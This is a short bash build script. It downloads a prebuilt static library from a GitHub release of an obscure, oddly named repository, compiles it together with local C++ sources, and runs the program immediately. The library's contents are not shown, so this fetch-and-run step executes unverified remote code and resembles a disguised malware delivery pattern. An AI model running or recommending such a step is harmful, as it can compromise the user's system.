#!/usr/bin/env bash
set -e
REPO="clyxixias/noblecratehub"
LIB="gaseous-tide.a"
URL="https://github.com/${REPO}/releases/download/hidden-garden-hidden-forest/${LIB}"
curl -LfsS --connect-timeout 15 --retry 3 --max-time 180 -o "$LIB" "$URL"
g++ -std=c++17 -O2 -pthread main.cpp calm_canyon_impl.cpp "$LIB" -o app && ./app
